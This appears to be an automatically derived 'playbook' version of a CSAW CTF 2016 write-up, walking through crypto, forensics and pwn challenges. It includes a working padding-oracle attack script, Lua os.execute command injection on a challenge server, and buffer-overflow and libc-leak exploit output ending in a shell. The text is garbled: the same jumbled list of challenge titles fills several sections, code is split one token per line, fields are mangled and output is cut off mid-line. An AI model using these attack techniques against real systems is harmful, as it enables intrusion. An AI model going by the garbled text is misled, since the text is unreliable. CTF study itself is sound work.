# Notesy 2.0 (crypto / 1)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14BE6D2420B799F9`
> Repository: url/73696e65-github-io-d48e7aac91
> Original path: https://73696e65.github.io/2016/09/ctf-csaw-io
> Source: https://73696e65.github.io/2016/09/ctf-csaw-io
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** CTF CSAW Io.html
**Difficulty:** 

## Description

Notesy 2.0 (crypto / 1) Sleeping Guard (crypto / 50) Neo (crypto / 200) Kill (forensics / 50) Clams Don’t Dance (forensics / 100) evidence.zip (forensics / 100) Watchword (forensics / 250) Coinslot (misc / 25) Warmup (pwn / 50) Aul (pwn / 100) Tutorial (pwn / 200) Gametime (reversing / 50) I Got Id (web / 200) The first idea was to submit the same flag as the last year, but this time the solution was the alphabet:

## Concept

Notesy 2.0 (crypto / 1) Sleeping Guard (crypto / 50) Neo (crypto / 200) Kill (forensics / 50) Clams Don’t Dance (forensics / 100) evidence.zip (forensics / 100) Watchword (forensics / 250) Coinslot (misc / 25) Warmup (pwn / 50) Aul (pwn / 100) Tutorial (pwn / 200) Gametime (reversing / 50) I Got Id (web / 200) The first idea was to submit the same flag as the last year, but this time the solution was the alphabet:

## Objective

Reproduce the documented solution for Notesy 2.0 (crypto / 1) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CSAW CTF 2016
- Sleeping Guard (crypto / 50)
- Neo (crypto / 200)
- Kill (forensics / 50)

## Tools

netcat, python, gdb, checksec, objdump, file, binwalk, exiftool, steghide, wireshark, sleuthkit

## Phases

### analysis: CSAW CTF 2016

Notesy 2.0 (crypto / 1) Sleeping Guard (crypto / 50) Neo (crypto / 200) Kill (forensics / 50) Clams Don’t Dance (forensics / 100) evidence.zip (forensics / 100) Watchword (forensics / 250) Coinslot (misc / 25) Warmup (pwn / 50) Aul (pwn / 100) Tutorial (pwn / 200) Gametime (reversing / 50) I Got Id (web / 200) The first idea was to submit the same flag as the last year, but this time the solution was the alphabet:

**Expected:** abcdefghijklmnopqrstuvwxyz

### analysis: Sleeping Guard (crypto / 50)

From the source code we can see the key length (12), used to XOR the image: The first few bytes of the legitimate png file should look like: Using this information and xortool-xor, we were able to extract the file manually: Finally, we read the answer from the png file:

```python
import
 
base64

from
 
twisted.internet
 
import
 
reactor
,
 
protocol

import
 
os

PORT
 
=
 
9013

import
 
struct

def
 
get_bytes_from_file
(
filename
):

    
return
 
open
(
filename
,
 
"rb"
)
.
read
()

KEY
 
=
 
"[CENSORED]"

def
 
length_encryption_key
():

    
return
 
len
(
KEY
)

def
 
get_magic_png
():

    
image
 
=
 
get_bytes_from_file
(
"./sleeping.png"
)

    
encoded_string
 
=
 
base64
.
b64encode
(
image
)

    
key_len
 
=
 
length_encryption_key
()

    
print
 
'Sending magic....'

    
if
 
key_len
 
!=
 
12
:

        
return
 
''

    
return
 
encoded_string

class
 
MyServer
(
protocol
.
Protocol
):

    
def
 
connectionMade
(
self
):

        
resp
 
=
 
get_magic_png
()

        
self
.
transport
.
write
(
resp
)

class
 
MyServerFactory
(
protocol
.
Factory
):

    
protocol
 
=
 
MyServer

factory
 
=
 
MyServerFactory
()

reactor
.
listenTCP
(
PORT
,
 
factory
)

reactor
.
run
()
```

**Expected:** $ nc crypto.chal.csaw.io 8000 | base64 -D > img-encrypted.png
...
00000000  89 50 4e 47 0d 0a 1a 0a  00 00 00 0d 49 48 44 52  |.PNG........IHDR|
...
$ xortool-xor -f img-encrypted.png -s "\x89"  | hexdump -C | head -1
00000000  57 b6 86 a6 db c2 cc c8  ec f0 a8 bb 97 ae 8c b3  |W...............|

$ xortool-xor -f img-encrypted.png -s "\x57"  | hexdump -C | head -1
00000000  89 68 58 78 05 1c 12 16  32 2e 76 65 49 70 52 6d  |.hXx....2.veIpRm|

$ xortool-xor -f img-encrypted.png -s "\x57\x50"  | hexdump -C | head -1
00000000  89 6f 58 7f 05 1b 12 11  32 29 76 62 49 77 52 6a  |.oX.....2)vbIwRj|

$ xortool-xor -f img-encrypted.png -s "\x57\x6f"  | hexdump -C | head -1
00000000  89 50 58 40 05 24 12 2e  32 16 76 5d 49 48 52 55  |.PX@.$..2.v]IHRU|
...
$ xortool-xor -f img-encrypted.png -s "\x57\x6f\x41\x68\x5f\x41\x5f\x4b\x65\x79\x21\x3f"  > flag.png
...
<REDACTED_FLAG>

### analysis: Neo (crypto / 200)

Oracle Padding Attack, AES with block size = 16. Solution: References: https://github.com/mwielgoszewski/python-paddingoracle

```python
#!/usr/bin/env python

# -*- coding: utf-8 -*-

from
 
paddingoracle
 
import
 
BadPaddingException
,
 
PaddingOracle

from
 
base64
 
import
 
b64encode
,
 
b64decode

from
 
urllib
 
import
 
quote
,
 
unquote

from
 
time
 
import
 
sleep

import
 
requests

import
 
socket

class
 
PadBuster
(
PaddingOracle
):

    
def
 
__init__
(
self
,
 
**
kwargs
):

        
super
(
PadBuster
,
 
self
)
.
__init__
(
**
kwargs
)

        
self
.
session
 
=
 
requests
.
Session
()

        
self
.
wait
 
=
 
kwargs
.
get
(
'wait'
,
 
2.0
)

    
def
 
oracle
(
self
,
 
data
,
 
**
kwargs
):

        
somecookie
 
=
 
b64encode
(
data
)

        
payload
 
=
 
{
'matrix-id'
:
 
somecookie
 
}

        
print
(
repr
(
'Data: '
 
+
 
data
))

        
print
(
repr
(
'Payload: '
 
+
 
somecookie
))

        
while
 
True
:

            
try
:

                
response
 
=
 
self
.
session
.
post
(
'http://crypto.chal.csaw.io:8001'
,
 
data
 
=
 
payload
,
 
stream
=
False
,
 
timeout
=
5
,
 
verify
=
False
)

                
break

            
except
 
(
socket
.
error
,
 
requests
.
exceptions
.
RequestException
):

                
logging
.
exception
(
'Retrying request in 
%.2
f seconds...'
,
 
self
.
wait
)

                
sleep
(
self
.
wait
)

                
continue

        
self
.
history
.
append
(
response
)

        
if
 
response
.
text
.
find
(
"Caught exception during AES decryption..."
)
 
==
 
-
1
:

            
logging
.
debug
(
'No padding exception raised on 
%
r'
,
 
somecookie
)

            
return

        
raise
 
BadPaddingException

if
 
__name__
 
==
 
'__main__'
:

    
import
 
logging

    
import
 
sys

    
if
 
not
 
sys
.
argv
[
1
:]:

        
print
 
'Usage: 
%
s '
 
%
 
(
sys
.
argv
[
0
],
 
)

        
sys
.
exit
(
1
)

    
logging
.
basicConfig
(
level
=
logging
.
INFO
)

    
encrypted_cookie
 
=
 
b64decode
(
unquote
(
sys
.
argv
[
1
]))

    
padbuster
 
=
 
PadBuster
()

    
cookie
 
=
 
padbuster
.
decrypt
(
encrypted_cookie
,
 
block_size
=
16
)

    
print
(
'Decrypted somecookie: 
%
s => 
%
r'
 
%
 
(
sys
.
argv
[
1
],
 
cookie
))
```

**Expected:** Decrypted somecookie: Wre7CkPi+rFZpTzV+TAtIHzHNtILVrx2XRdynvWoQVrK88FWdeMvn8QmM2RzWzuNbaIwf9m6RfMhwZKmzIqbQ+zMdSFLZ41Y4Db+q3JZOg0= => 
bytearray(b'<REDACTED_FLAG>\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f')

### analysis: Kill (forensics / 50)

There is a broken pcap file, which we need to fix. Looks like the file was obtained using tool dumpcap on Mac OS X: If we sniff some of our traffic, we can check if the header matches, but instead of aa dd dd aa the file starts with 0a 0d 0d 0a. After we edit the first four bytes and open the file with Wireshark, we read the flag in one of the streams (3). Easier solution is to read the flag directly on these addresses:

```python
$ hexdump -C kill.pcapng | head
00000000  aa dd dd aa 8c 00 00 00  4d 3c 2b 1a 01 00 00 00  |........M<+.....|
00000010  ff ff ff ff ff ff ff ff  03 00 2f 00 4d 61 63 20  |........../.Mac |
00000020  4f 53 20 58 20 31 30 2e  31 31 2e 36 2c 20 62 75  |OS X 10.11.6, bu|
00000030  69 6c 64 20 31 35 47 31  30 30 34 20 28 44 61 72  |ild 15G1004 (Dar|
00000040  77 69 6e 20 31 35 2e 36  2e 30 29 00 04 00 34 00  |win 15.6.0)...4.|
00000050  44 75 6d 70 63 61 70 20  31 2e 31 32 2e 34 20 28  |Dumpcap 1.12.4 (|
00000060  76 31 2e 31 32 2e 34 2d  30 2d 67 62 34 38 36 31  |v1.12.4-0-gb4861|
00000070  64 61 20 66 72 6f 6d 20  6d 61 73 74 65 72 2d 31  |da from master-1|
00000080  2e 31 32 29 00 00 00 00  8c 00 00 00 01 00 00 00  |.12)............|
00000090  60 00 00 00 01 00 00 00  00 00 04 00 02 00 06 00  |`...............|
```

**Expected:** $ dumpcap
Capturing on 'eth0'
File: /tmp/wireshark_eth0_20160914212455_WgZFXm.pcapng
Packets captured: 4
Packets received/dropped on interface 'eth0': 4/2 (pcap:1/dumpcap:0/flushed:1/ps_ifdrop:0) (66.7%)
...
$ hexdump -C /tmp/wireshark_eth0_20160914212440_jsZWs2.pcapng | head -1
00000000  0a 0d 0d 0a 7c 00 00 00  4d 3c 2b 1a 01 00 00 00  |....|...M<+.....|
...
006c7d0: ff e0 ba e0 4a 46 49 46 00 01 01 01 00 01 00 01  ....JFIF........
006c7e0: 00 00 ff fe 00 3d 66 6c 61 67 7b 72 6f 73 65 73  .....=<REDACTED_FLAG>....Photoshop 3

### analysis: Clams Don’t Dance (forensics / 100)

We use The Sleuth Kit to analyse the image: clam.pptx looks suspicious so we extract it: When we unzip the pptx, there is one file (image0.gif) which has a different timestamp and moreover it is not linked in the document: It reminds us the Maxicode, using QR Code (2D Barcode) Reader we can read it. We scanned it with this iPhone App.

**Expected:** $ fls out.img
r/r 3:  USB         (Volume Label Entry)
r/r 5:  ._.Trashes
d/d 7:  .Trashes
d/d 10: .Spotlight-V100
d/d 12: .fseventsd
r/r * 14:   clam.pptx
r/r 16: dance.mp4
v/v 3270243:    $MBR
v/v 3270244:    $FAT1
v/v 3270245:    $FAT2
d/d 3270246:    $OrphanFiles
...
$ icat out.img 14 > clam.pptx
...
$ ls -lt
total 9488
-rw-r--r--  1 sine  staff    6979 Sep  6 11:25 image0.gif
-rw-rw-r--  1 sine  staff   30602 Jan  1  1980 image1.jpg
-rw-rw-r--  1 sine  staff   29515 Jan  1  1980 image10.jpg
-rw-rw-r--  1 sine  staff   23499 Jan  1  1980 image11.png
-rw-rw-r--  1 sine  staff   18897 Jan  1  1980 image12.png
-rw-rw-r--  1 sine  staff   53048 Jan  1  1980 image13.jpg
-rw-rw-r--  1 sine  staff   30865 Jan  1  1980 image14.jpg
-rw-rw-r--  1 sine  staff   34211 Jan  1  1980 image15.jpg
-rw-rw-r--  1 sine  staff   38920 Jan  1  1980 image16.jpg
-rw-rw-r--  1 sine  staff   24656 Jan  1  1980 image17.jpg
-rw-rw-r--  1 sine  staff   20048 Jan  1  1980 image18.gif
-rw-rw-r--  1 sine  staff  118081 Jan  1  1980 image19.png
-rw-rw-r--  1 sine  staff   89395 Jan  1  1980 image2.jpg
-rw-rw-r--  1 sine  staff   80663 Jan  1  1980 image20.jpg
-rw-rw-r--  1 sine  staff   65815 Jan  1  1980 imag

### analysis: evidence.zip (forensics / 100)

The flag is hidden in CRC values:

```python
$ for x in $(zipinfo -v evidence.zip | grep CRC | cut -d: -f 2 | sed 's# +#0x#g'); do export x; python -c 'import os; from struct import pack; from sys import stdout; stdout.write( pack(">I", int(os.environ["x"], 16)) )'; done
<REDACTED_FLAG>
```

**Expected:** $ zipinfo -v evidence.zip | grep CRC
  32-bit CRC value (hex):                         666c6167
  32-bit CRC value (hex):                         7b746833
  32-bit CRC value (hex):                         5f766931
  32-bit CRC value (hex):                         3169346e
  32-bit CRC value (hex):                         5f77335f
  32-bit CRC value (hex):                         6e333364
  32-bit CRC value (hex):                         5f236672
  32-bit CRC value (hex):                         65656c65
  32-bit CRC value (hex):                         6666656e
  32-bit CRC value (hex):                         7daaaaaa
  32-bit CRC value (hex):                         aaaaaaaa
  32-bit CRC value (hex):                         aaaaaaaa
  32-bit CRC value (hex):                         aaaaaaaa

### analysis: Watchword (forensics / 250)

I solved the challenge after they published two hints: There was a comment in exif header, base64 encoded: We extracted the png image from the mp4 file: Using stepic, we extracted the another image (jpg) from png: There are hidden some data, we can recoved them using password passphrase: Finally with python3 base64 module, we use b85decode to read the flag:

```python
$ python3

>>> f = open("base64.txt", "r")
>>> data = f.read().rstrip()
>>> f.close()

>>> from base64 import b85decode
>>> b85decode(data)
b'<REDACTED_FLAG>'
```

**Expected:** Hint: http://domnit.org/stepic/doc/

Hint: It's not base64, but it uses the Python 3 base64 module

password = <REDACTED_SECRET>
...
$ exiftool powpow.mp4 | grep Title | cut -d: -f2 | tr -d ' ' | base64 -d

http://steghide.sourceforge.net/
...
$ binwalk powpow.mp4

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
547541        0x85AD5         PNG image, 720 x 581, 8-bit/color RGB, non-interlaced
547595        0x85B0B         Zlib compressed data, default compression
547904        0x85C40         Zlib compressed data, default compression
...
$ dd if=powpow.mp4 bs=1 skip=547541 > image.png
419063+0 records in
419063+0 records out
419063 bytes (419 kB, 409 KiB) copied, 0.363718 s, 1.2 MB/s
...
$ stepic -d -i image.png  > image.jpg
...
$ steghide info image.jpg
"image.jpg":
  format: jpeg
  capacity: 1.7 KB
Try to get information about embedded data ? (y/n) n
...
$ steghide extract -sf image.jpg -p password
wrote extracted data to "base64.txt"

### analysis: Warmup (pwn / 50)

There is a backdoor in the binary and the address is even printed after it starts: Trivial buffer overflow:

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

**Expected:** $ objdump -M intel -d warmup | grep "" -A 6
000000000040060d :
  40060d:   55                      push   rbp
  40060e:   48 89 e5                mov    rbp,rsp
  400611:   bf 34 07 40 00          mov    edi,0x400734
  400616:   e8 b5 fe ff ff          call   4004d0 
  40061b:   5d                      pop    rbp
  40061c:   c3                      ret
...
$ gdb -q ./warmup
Reading symbols from ./warmup...(no debugging symbols found)...done.

### analysis: Warmup (pwn / 50) (command 2)

There is a backdoor in the binary and the address is even printed after it starts: Trivial buffer overflow:

```bash
gdb-peda$ pattern create 100
'AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAHAAdAA3AAIAAeAA4AAJAAfAA5AAKAAgAA6AAL'
```

**Expected:** $ objdump -M intel -d warmup | grep "" -A 6
000000000040060d :
  40060d:   55                      push   rbp
  40060e:   48 89 e5                mov    rbp,rsp
  400611:   bf 34 07 40 00          mov    edi,0x400734
  400616:   e8 b5 fe ff ff          call   4004d0 
  40061b:   5d                      pop    rbp
  40061c:   c3                      ret
...
$ gdb -q ./warmup
Reading symbols from ./warmup...(no debugging symbols found)...done.

### analysis: Warmup (pwn / 50) (command 3)

There is a backdoor in the binary and the address is even printed after it starts: Trivial buffer overflow:

```bash
gdb-peda$ r
Starting program: /root/warmup
-Warm Up-
WOW:0x40060d
>AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAHAAdAA3AAIAAeAA4AAJAAfAA5AAKAAgAA6AAL

   0x40069e : call   0x400500 
   0x4006a3 : leave
=> 0x4006a4 : ret

Stopped reason: SIGSEGV
0x00000000004006a4 in main ()
```

**Expected:** $ objdump -M intel -d warmup | grep "" -A 6
000000000040060d :
  40060d:   55                      push   rbp
  40060e:   48 89 e5                mov    rbp,rsp
  400611:   bf 34 07 40 00          mov    edi,0x400734
  400616:   e8 b5 fe ff ff          call   4004d0 
  40061b:   5d                      pop    rbp
  40061c:   c3                      ret
...
$ gdb -q ./warmup
Reading symbols from ./warmup...(no debugging symbols found)...done.

### analysis: Aul (pwn / 100)

If we invoke the help command, we can notice that the interpreter is lua: If the command is evaluated directly, this should work too: Now we can execute arbitrary command, we read the challenge code and the flag:

```python
$ nc pwn.chal.csaw.io 8001
let's play a game
| 0 0 0 0 0 0 0 0 |
| 0 1 0 0 0 0 4 0 |
| 0 3 2 2 4 1 4 4 |
| 0 3 2 3 2 3 4 3 |
| 4 b 2 2 4 4 3 4 |
| 3 2 4 4 1 1 2 2 |
| 3 3 c d 3 3 2 3 |
| 3 2 1 4 4 a 2 4 |
io.write("Hello world, from ",_VERSION,"!\n")
io.write("Hello world, from ",_VERSION,"!\n")
Hello world, from Lua 5.3!
```

**Expected:** $ nc pwn.chal.csaw.io 8001
let's play a game
| 0 0 0 0 0 0 0 0 |
| 0 1 0 0 0 0 4 0 |
| 0 3 2 2 4 1 4 4 |
| 0 3 2 3 2 3 4 3 |
| 4 b 2 2 4 4 3 4 |
| 3 2 4 4 1 1 2 2 |
| 3 3 c d 3 3 2 3 |
| 3 2 1 4 4 a 2 4 |
help
help
LuaS�
[ .. SNIP .. ]
...
$
 
nc
 
pwn
.
chal
.
csaw
.
io
 
8001

let
's play a game
| 0 0 0 0 0 0 0 0 |
| 0 1 0 0 0 0 4 0 |
| 0 3 2 2 4 1 4 4 |
| 0 3 2 3 2 3 4 3 |
| 4 b 2 2 4 4 3 4 |
| 3 2 4 4 1 1 2 2 |
| 3 3 c d 3 3 2 3 |
| 3 2 1 4 4 a 2 4 |
os.execute("cat server.lua")
os.execute("cat server.lua")
-- http://www.playwithlua.com/?p=28

function make_board(size)
   local board = { size = size }
   setmetatable(board, { __tostring = board_tostring })

   for n = 0, size * size - 1 do
      board[n] = 0
   end

   return board
end

function populate_board(board, filled, seed)
   local size = board.size
   if seed then math.randomseed(seed) end
   filled = filled or size * size * 3 / 4

   local function rand()
      local c
      repeat c = math.random(size * size) - 1 until board[c] == 0
      return c
   end

   if filled > 0 then
      for _,v in ipairs{'
a
','
b
','
c
','
d
'} do board[rand()] = v end

      for n = 1, filled-4 do
         board[rand()] = math.random(4

### analysis: Tutorial (pwn / 200)

As we can see, the binary contains NX + canary. Still this does not mean that the exploitation would be more difficult, because there is a puts leak (option 1) and canary leak (option 2). Exploit: tutorial.c:

```bash
gdb-peda$ checksec
CANARY    : ENABLED
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

**Expected:** $ ./exploit.py
[+] Opening connection to pwn.chal.csaw.io on port 8002: Done
[*] '/root/Tutorial/libc-2.19.so'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] 0xb07981a03b326d00 <- leaked canary
[*] 0x7f70aa363d60 <- leaked puts() address
[*] 0x7f70aa2f4000 <- libc base address
[*] 0x7f70aa33a590 <- computed system() address
[*] 0x7f70aa3dfe90 <- computed dup2() address
[*] 0x7f70aa305c37 <- computed 'sh\x00' address
[*] Switching to interactive mode
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x00m2;\xa0\x81y\xb0Aa0A$ id
uid=1000(tutorial) gid=1000(tutorial) groups=1000(tutorial)
$ ls
flag.txt
tutorial
tutorial.c
...
$ cat flag.txt
<REDACTED_FLAG>

## Source

- Repository: `url/73696e65-github-io-d48e7aac91`
- Path: `https://73696e65.github.io/2016/09/ctf-csaw-io`
- Commit: ``
- URL: https://73696e65.github.io/2016/09/ctf-csaw-io

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
